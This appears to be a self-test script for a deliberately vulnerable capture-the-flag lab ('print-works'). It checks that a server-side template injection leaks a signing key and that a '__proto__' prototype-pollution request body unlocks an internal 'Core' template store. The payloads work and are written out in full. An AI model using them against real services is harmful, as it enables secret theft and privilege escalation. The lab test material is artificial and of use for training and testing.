// Self-check for print-works (M23) — SSTI (read the signing key via an
// attacker-controlled template) -> prototype pollution (unlock the internal Core
// template store and render a Core control report).
import assert from "node:assert/strict";
import { createPrintWorksServer } from "../app/server.js";

const FLAG = "RP{print-works_k1_selftest}";
const events = [];
const srv = createPrintWorksServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const render = (template, data) => fetch(base + "/render", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ template, data }) }).then((r) => r.json());
// Raw body: needed so a literal "__proto__" survives as a JSON own key (JSON.stringify of a JS object would consume it as the prototype).
const renderRaw = (template, dataJson) => fetch(base + "/render", { method: "POST", headers: { "content-type": "application/json" }, body: `{"template":${JSON.stringify(template)},"data":${dataJson}}` }).then((r) => r.json());

try {
  assert.equal((await fetch(base + "/health")).status, 200);

  // Legit render: only the intended report fields appear.
  const ok = await render("Report: {{ report.title }} @ {{ $system.timestamp }}", { report: { title: "Weekly" } });
  assert.equal(ok.output, "Report: Weekly @ 1986-06-14T09:00:00Z");
  assert.equal(ok.core_templates_enabled, false);

  // --- k1: SSTI — an attacker-controlled template reads the signing key in scope. ---
  const leak = await render("{{ $system.reportSigningKey }}", {});
  assert.equal(leak.output, FLAG, "SSTI leaks the report-signing key (k1 flag)");
  assert.equal(events.length, 0);

  // Core templates are NOT reachable without the pollution, even with SSTI.
  const noCore = await render("{{ core.incidentReport }}", {});
  assert.equal(noCore.output, "", "core store not exposed without prototype pollution");
  assert.equal(noCore.core_templates_enabled, false);
  assert.equal(events.length, 0);

  // --- k2: prototype pollution unlocks the Core store; attacker template renders it. ---
  const pwn = await renderRaw("{{ core.incidentReport }}", '{"__proto__":{"allowCoreTemplates":true}}');
  assert.equal(pwn.core_templates_enabled, true, "fresh options object inherited the polluted flag");
  assert.ok(pwn.output.includes("CORE-NODE core-registry-1 / smart-city-core"), "rendered the internal Core control report");
  assert.equal(events.length, 1);
  assert.equal(events[0].event, "impact.proven");
  assert.equal(events[0].evidence.action, "rendered_core_control_report");
  assert.equal(events[0].evidence.via, "ssti->prototype_pollution");

  // Impact emitted once.
  await render("{{ core.nodeRoster }}", {});
  assert.equal(events.length, 1, "impact emitted only once");

  console.log("[print-works] self-test OK — SSTI leaks the signing key; prototype pollution unlocks Core templates and renders a control report.");
} finally {
  delete Object.prototype.allowCoreTemplates; // hygiene within the test process
  srv.close();
}
